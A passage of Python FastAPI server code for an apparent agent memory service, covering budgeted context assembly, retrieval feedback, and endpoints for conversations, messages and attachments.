                    profile_id, conversation_uuid, req.recent_messages,
                )
            else:
                msg_rows = await conn.fetch(
                    """
                    SELECT m.id, m.role, m.content, m.sequence_number, m.created_at,
                           c.hermes_session_id
                    FROM messages m
                    JOIN conversations c ON m.conversation_id = c.id
                    WHERE m.profile_id = $1
                    ORDER BY m.created_at DESC
                    LIMIT $2
                    """,
                    profile_id, req.recent_messages,
                )

    # ── Shape each layer, then spend the budget on it in pyramid order ──
    # budget_chars == 0 is the documented "uncapped" escape hatch; a huge
    # sentinel keeps the single code path below instead of branching.
    remaining: int | float = req.budget_chars if req.budget_chars > 0 else math.inf
    used = 0
    dropped: dict[str, int] = {}
    payload: dict = {}

    if "profile" in wanted:
        doc = (profile_row["profile_doc"] if profile_row else "") or ""
        text, cost, truncated = _fit_text(doc, remaining)
        remaining -= cost
        used += cost
        payload["profile"] = {
            "text": text,
            "updated_at": (
                profile_row["profile_doc_updated_at"].isoformat()
                if profile_row and profile_row["profile_doc_updated_at"] else None
            ),
            "truncated": truncated,
        }

    if "topics" in wanted:
        topics = [
            {
                "id": str(r["id"]),
                "title": r["title"],
                "summary": r["summary"],
                "updated_at": r["updated_at"].isoformat(),
            }
            for r in topic_rows
        ]
        kept, cost, n_dropped = _fit_items(topics, ("title", "summary"), remaining)
        remaining -= cost
        used += cost
        dropped["topics"] = n_dropped
        payload["topics"] = kept

    if "facts" in wanted:
        fact_items = _rrf_merge(vec_rows, kw_rows, req.top_k) if hybrid else vec_rows
        facts = [
            {
                "fact_id": m["id"],
                "text": m["text"],
                "distance": m["distance"],
                "score": _similarity_score(m["distance"]) if m["distance"] is not None else None,
                "fact_type": m["fact_type"],
                "source": m["source"],
            }
            for m in fact_items
        ]
        # R7-C2: observational only. Measured on what retrieval *found*, before
        # the R7-C1 budget is applied — recall quality and budget pressure are
        # independent signals and must not be conflated. A fact that was
        # retrieved well and then dropped for space is a budget event, reported
        # in `budget.dropped`; counting it as a recall miss here would make a
        # too-small budget look like a degrading index.
        # Context recall is also tracked separately from /memory/search: prefetch
        # fires every agent turn, search only when the model asks, and pooling
        # them would hide a regression in either one.
        _log_recall("context", _recall_signal(facts), hybrid=hybrid)
        kept, cost, n_dropped = _fit_items(facts, ("text",), remaining)
        remaining -= cost
        used += cost
        dropped["facts"] = n_dropped
        payload["facts"] = kept

    if "messages" in wanted:
        messages = [
            {
                "message_id": str(r["id"]),
                "role": r["role"],
                "content": r["content"],
                "sequence_number": r["sequence_number"],
                "session_id": r["hermes_session_id"],
            }
            for r in msg_rows  # newest-first: _fit_items drops the oldest
        ]
        kept, cost, n_dropped = _fit_items(messages, ("content",), remaining)
        used += cost
        dropped["messages"] = n_dropped
        payload["messages"] = list(reversed(kept))  # restore chronological order

    payload["content_trust"] = {
        layer: MEMORY_CONTEXT_CONTENT_TRUST for layer in CONTEXT_LAYERS if layer in wanted
    }
    payload["budget"] = _budget_report(req.budget_chars, used, dropped)

    if payload["budget"]["dropped"]:
        # WARNING, not DEBUG: a bitten budget means the agent answered with
        # less memory than exists, which is the first thing to check when
        # someone reports "it forgot something it definitely knew".
        logger.warning(
            "context budget exceeded: limit=%d used=%d dropped=%s",
            req.budget_chars, used, payload["budget"]["dropped"],
        )
    return payload


@app.post("/api/v1/memory/feedback")
async def memory_feedback(request: Request, req: FeedbackRequest):
    """Submit feedback about a retrieval result."""
    profile_id = await authenticate(request)
    await check_rate_limit(profile_id)

    fact_uuid = parse_uuid(req.fact_id, field="fact_id") if req.fact_id else None
    query = guard_sensitive_text(req.query, field="query")
    expected = guard_sensitive_text(req.expected_result, field="expected_result")
    actual = guard_sensitive_text(req.actual_result, field="actual_result")
    notes = guard_sensitive_text(req.notes, field="notes")

    async with db_transaction(profile_id) as conn:
        await conn.execute(
            """
            INSERT INTO feedback (profile_id, fact_id, query, expected_result, actual_result, rating, notes)
            VALUES ($1, $2, $3, $4, $5, $6, $7)
            """,
            profile_id,
            fact_uuid,
            query, expected, actual, req.rating, notes,
        )

    return {"status": "feedback recorded"}


# ── Episodic Endpoints ─────────────────────────────────────────────────────

@app.post("/api/v1/conversations")
async def create_conversation(request: Request, req: CreateConversationRequest):
    """Create a new conversation."""
    profile_id = await authenticate(request)
    await check_rate_limit(profile_id)

    conv_id = uuid.uuid4()
    title = guard_sensitive_text(req.title, field="title")
    source = guard_sensitive_text(req.source, field="source")
    metadata = guard_sensitive_json(req.metadata, field="metadata")
    hermes_id = guard_sensitive_text(req.hermes_session_id, field="hermes_session_id") if req.hermes_session_id else None
    async with db_transaction(profile_id) as conn:
        await conn.execute(
            """
            INSERT INTO conversations (id, profile_id, title, source, metadata, hermes_session_id)
            VALUES ($1, $2, $3, $4, $5, $6)
            """,
            conv_id, profile_id, title, source, json.dumps(metadata), hermes_id,
        )

    return {"conversation_id": str(conv_id)}


@app.post("/api/v1/conversations/ensure")
async def ensure_conversation(request: Request, req: EnsureConversationRequest):
    """Create or return the conversation for a Hermes session id."""
    profile_id = await authenticate(request)
    await check_rate_limit(profile_id)

    title = guard_sensitive_text(req.title, field="title")
    source = guard_sensitive_text(req.source, field="source")
    metadata = guard_sensitive_json(req.metadata, field="metadata")
    hermes_id = guard_sensitive_text(req.hermes_session_id, field="hermes_session_id")
    async with db_transaction(profile_id) as conn:
        conv_id = await conn.fetchval(
            """
            INSERT INTO conversations (id, profile_id, hermes_session_id, title, source, metadata)
            VALUES ($1, $2, $3, $4, $5, $6)
            ON CONFLICT (hermes_session_id, profile_id) DO UPDATE SET
                updated_at = NOW(),
                title = COALESCE(EXCLUDED.title, conversations.title)
            RETURNING id
            """,
            uuid.uuid4(), profile_id, hermes_id, title, source, json.dumps(metadata),
        )

    return {"conversation_id": str(conv_id)}


@app.get("/api/v1/conversations/{conversation_id}/messages")
async def get_messages(
    request: Request,
    conversation_id: str,
    limit: int = 50,
    offset: int = 0,
):
    """Get paginated messages for a conversation."""
    profile_id = await authenticate(request)
    await check_rate_limit(profile_id)

    cid = parse_uuid(conversation_id, field="conversation_id")

    if limit < 1 or limit > 200:
        raise HTTPException(status_code=status.HTTP_400_BAD_REQUEST, detail="limit must be 1-200")
    if offset < 0:
        raise HTTPException(status_code=status.HTTP_400_BAD_REQUEST, detail="offset must be >= 0")

    async with db_transaction(profile_id) as conn:
        # Verify conversation exists and belongs to tenant
        conv = await conn.fetchrow(
            "SELECT id FROM conversations WHERE id = $1 AND profile_id = $2", cid, profile_id
        )
        if not conv:
            raise HTTPException(status_code=status.HTTP_404_NOT_FOUND, detail="Conversation not found")

        rows = await conn.fetch(
            """
            SELECT m.*
            FROM messages m
            WHERE m.conversation_id = $1
            ORDER BY m.sequence_number ASC
            LIMIT $2 OFFSET $3
            """,
            cid, limit, offset,
        )

    return {
        "conversation_id": conversation_id,
        "limit": limit,
        "offset": offset,
        "messages": [
            {
                "message_id": str(r["id"]),
                "sequence_number": r["sequence_number"],
                "role": r["role"],
                "content": r["content"],
                "tool_call_id": r["tool_call_id"],
                "tool_name": r["tool_name"],
                "token_count": r["token_count"],
                "created_at": r["created_at"].isoformat() if r["created_at"] else None,
            }
            for r in rows
        ],
    }


@app.post("/api/v1/conversations/{conversation_id}/messages")
async def append_message(request: Request, conversation_id: str, req: AppendMessageRequest):
    """Append a message to a conversation."""
    profile_id = await authenticate(request)
    await check_rate_limit(profile_id)

    cid = parse_uuid(conversation_id, field="conversation_id")
    content = guard_sensitive_text(req.content, field="content")
    reasoning = guard_sensitive_text(req.reasoning, field="reasoning")
    tool_call_id = guard_sensitive_text(req.tool_call_id, field="tool_call_id")
    tool_name = guard_sensitive_text(req.tool_name, field="tool_name")
    tool_calls = (
        guard_sensitive_json(
            [tc.model_dump() for tc in req.tool_calls],
            field="tool_calls",
        )
        if req.tool_calls
        else None
    )
    metadata = guard_sensitive_json(req.metadata, field="metadata")

    async with db_transaction(profile_id) as conn:
        conv = await conn.fetchrow(
            "SELECT id FROM conversations WHERE id = $1 FOR UPDATE",
            cid,
        )
        if not conv:
            raise HTTPException(status_code=status.HTTP_404_NOT_FOUND, detail="Conversation not found")

        seq_row = await conn.fetchrow(
            "SELECT COALESCE(MAX(sequence_number), 0) + 1 AS next_seq FROM messages WHERE conversation_id = $1",
            cid,
        )
        seq = seq_row["next_seq"]

        msg_id = uuid.uuid4()
        await conn.execute(
            """
            INSERT INTO messages (id, conversation_id, profile_id, sequence_number, role, content,
                                tool_call_id, tool_name, tool_calls, token_count, reasoning, metadata)
            VALUES ($1, $2, $3, $4, $5, $6, $7, $8, $9, $10, $11, $12)
            """,
            msg_id, cid, profile_id, seq, req.role, content,
            tool_call_id, tool_name,
            json.dumps(tool_calls) if tool_calls else None,
            req.token_count, reasoning, json.dumps(metadata),
        )

    return {"message_id": str(msg_id), "sequence_number": seq}


@app.post("/api/v1/conversations/{conversation_id}/messages/{message_id}/attachments")
async def upload_attachment(
    request: Request,
    conversation_id: str,
    message_id: str,
    req: AttachmentUpload,
):
    """Upload a binary attachment to a message."""
    profile_id = await authenticate(request)
    await check_rate_limit(profile_id)

    cid = parse_uuid(conversation_id, field="conversation_id")
    mid = parse_uuid(message_id, field="message_id")

    if len(req.data) > MAX_ATTACHMENT_SIZE:
        raise HTTPException(status_code=status.HTTP_413_REQUEST_ENTITY_TOO_LARGE, detail="Attachment too large")
    if req.size_bytes != len(req.data):
        raise HTTPException(
            status_code=status.HTTP_422_UNPROCESSABLE_ENTITY,
            detail="size_bytes must match data length",
        )
    if req.content_type not in ALLOWED_ATTACHMENT_TYPES:
        raise HTTPException(
            status_code=status.HTTP_422_UNPROCESSABLE_ENTITY,
            detail=f"content_type not allowed: {req.content_type}",
        )

    guard_sensitive_attachment(
        req.data,
        field="attachment",
        content_type=req.content_type,
        filename=req.filename,
    )

    sha = hashlib.sha256(req.data).hexdigest()
    att_id = uuid.uuid4()

    async with db_transaction(profile_id) as conn:
        msg = await conn.fetchrow(
            """
            SELECT id FROM messages
            WHERE id = $1 AND conversation_id = $2 AND profile_id = $3::uuid
            """,
            mid,
            cid,
            profile_id,
        )
        if not msg:
            raise HTTPException(status_code=status.HTTP_404_NOT_FOUND, detail="Message not found")

        await conn.execute(
            """
            INSERT INTO message_attachments (id, message_id, profile_id, content_type, filename,
                                             size_bytes, sha256, data)
            VALUES ($1, $2, $3, $4, $5, $6, $7, $8)
            """,
            att_id, mid, profile_id, req.content_type, req.filename,
            len(req.data), sha, req.data,
        )

    return {"attachment_id": str(att_id), "sha256": sha}
